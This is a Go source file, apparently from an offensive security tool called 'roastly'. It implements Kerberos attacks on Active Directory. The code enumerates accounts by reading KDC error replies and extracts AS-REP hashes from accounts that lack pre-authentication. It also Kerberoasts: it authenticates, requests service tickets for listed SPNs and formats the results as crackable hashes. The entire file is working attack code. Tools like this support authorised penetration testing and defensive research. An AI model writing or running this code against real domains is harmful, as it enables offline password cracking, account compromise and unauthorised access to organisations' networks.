package cli

import (
	"time"

	"github.com/fecailabs/roastly/internal/crypto"
	"github.com/fecailabs/roastly/internal/parse"
	"github.com/fecailabs/roastly/internal/request"
	"github.com/fecailabs/roastly/internal/roast"
)

func (e *engine) asRequestEtypes() []int {
	if e.cfg.Etype == "aes256" {
		return []int{request.EtypeAES256, request.EtypeAES128}
	}
	return []int{request.EtypeRC4}
}

func (e *engine) tgsEtype() int {
	if e.cfg.Etype == "aes256" {
		return request.EtypeAES256
	}
	return request.EtypeRC4
}

func nonce() uint32 {
	return uint32(time.Now().UnixNano() ^ (time.Now().UnixNano() >> 33))
}

func (e *engine) checkUser(user string) roast.Result {
	res := roast.Result{Mode: e.cfg.Mode, User: user, Realm: e.cfg.Realm}
	rep, err := e.sendASReqNoPreAuth(user)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	switch rep.Kind {
	case parse.KindError:
		res.Detail = parse.ErrorCodeLabel(rep.ErrorCode)
		switch rep.ErrorCode {
		case parse.ErrCodePreauthRequired, parse.ErrCodePreauthFailed:
			res.Status = roast.StatusValid
		case parse.ErrCodeCPrincipalUnknown:
			res.Status = roast.StatusUnknown
		case parse.ErrCodeClientRevoked:
			res.Status = roast.StatusDisabled
		default:
			res.Status = roast.StatusUnknown
		}
		return res
	case parse.KindASRep:
		res.Status = roast.StatusRoastable
		res.Detail = "DONT_REQ_PREAUTH"
		res.Etype = rep.Etype
		if e.cfg.Mode != "asrep" {
			return res
		}
		hash, err := roast.FormatASRepHash(e.pickUser(rep, user), e.pickRealm(rep), rep.Etype, rep.Cipher)
		if err != nil {
			res.Status = roast.StatusError
			res.Detail = err.Error()
			return res
		}
		res.Hash = hash
		return res
	}
	res.Status = roast.StatusError
	res.Detail = "unexpected reply type"
	return res
}

func (e *engine) pickUser(rep *parse.Reply, fallback string) string {
	if rep.Cname != "" {
		return rep.Cname
	}
	return fallback
}

func (e *engine) pickRealm(rep *parse.Reply) string {
	if rep.Crealm != "" {
		return rep.Crealm
	}
	return e.cfg.Realm
}

func (e *engine) sendASReqNoPreAuth(user string) (*parse.Reply, error) {
	now := time.Now().UTC()
	msg := request.ASReqNoPreAuth(user, e.cfg.Realm, e.asRequestEtypes(), nonce(), now)
	data, err := e.exchange(msg)
	if err != nil {
		return nil, err
	}
	return parse.Parse(data)
}

func (e *engine) runKerberoast(spns []string) int {
	now := time.Now().UTC()
	key := crypto.NTHash(e.cfg.Password)
	msg, err := request.ASReqPreAuth(e.cfg.User, e.cfg.Realm, key, []int{request.EtypeRC4}, nonce(), now, nil)
	if err != nil {
		e.out.Message("roastly: %v", err)
		return 1
	}
	data, err := e.exchange(msg)
	if err != nil {
		e.emitKerberoastFailure(roast.StatusError, err.Error())
		return 1
	}
	rep, err := parse.Parse(data)
	if err != nil {
		e.emitKerberoastFailure(roast.StatusError, err.Error())
		return 1
	}
	if rep.Kind == parse.KindError {
		if rep.ErrorCode == parse.ErrCodePreauthFailed {
			e.emitKerberoastFailure(roast.StatusBadPassword, parse.ErrorCodeLabel(rep.ErrorCode))
			e.out.Message("roastly: pre-authentication failed for %s, check the password", e.cfg.User)
			return 1
		}
		e.emitKerberoastFailure(roast.StatusError, parse.ErrorCodeLabel(rep.ErrorCode))
		return 1
	}
	plain, err := crypto.RC4HMACDecrypt(crypto.UsageASRepClientKey, key, rep.Cipher)
	if err != nil {
		e.emitKerberoastFailure(roast.StatusError, "cannot decrypt AS-REP with rc4-hmac (account may enforce AES)")
		return 1
	}
	_, sessionKey, err := parse.SessionKeyFromPlain(plain)
	if err != nil {
		e.emitKerberoastFailure(roast.StatusError, err.Error())
		return 1
	}
	realm := e.pickRealm(rep)
	tgt := request.TGT{Realm: realm, Raw: rep.TicketRaw, SessionKey: sessionKey, SessionEtype: 23}
	e.out.Message("authenticated %s@%s, requesting %d service ticket(s)", e.cfg.User, realm, len(spns))
	return e.runList(spns, func(spn string) roast.Result {
		return e.requestTGS(tgt, spn)
	})
}

func (e *engine) emitKerberoastFailure(status, detail string) {
	e.out.Result(roast.Result{
		Mode:   e.cfg.Mode,
		User:   e.cfg.User,
		Realm:  e.cfg.Realm,
		Status: status,
		Detail: detail,
	})
}

func (e *engine) requestTGS(tgt request.TGT, spn string) roast.Result {
	res := roast.Result{Mode: e.cfg.Mode, User: e.cfg.User, Realm: tgt.Realm, SPN: spn}
	now := time.Now().UTC()
	msg, err := request.TGSReq(tgt.Realm, e.cfg.User, spn, tgt, []int{e.tgsEtype()}, nonce(), now, nil)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	data, err := e.exchange(msg)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	rep, err := parse.Parse(data)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	if rep.Kind == parse.KindError {
		res.Detail = parse.ErrorCodeLabel(rep.ErrorCode)
		if rep.ErrorCode == parse.ErrCodeSPrincipalUnknown {
			res.Status = roast.StatusSPNUnknown
		} else {
			res.Status = roast.StatusUnknown
		}
		return res
	}
	hash, err := roast.FormatTGSRepHash(e.pickUser(rep, e.cfg.User), e.pickRealm(rep), rep.SPN(), rep.Etype, rep.Cipher)
	if err != nil {
		res.Status = roast.StatusError
		res.Detail = err.Error()
		return res
	}
	res.Status = roast.StatusRoastable
	res.Etype = rep.Etype
	res.Hash = hash
	return res
}
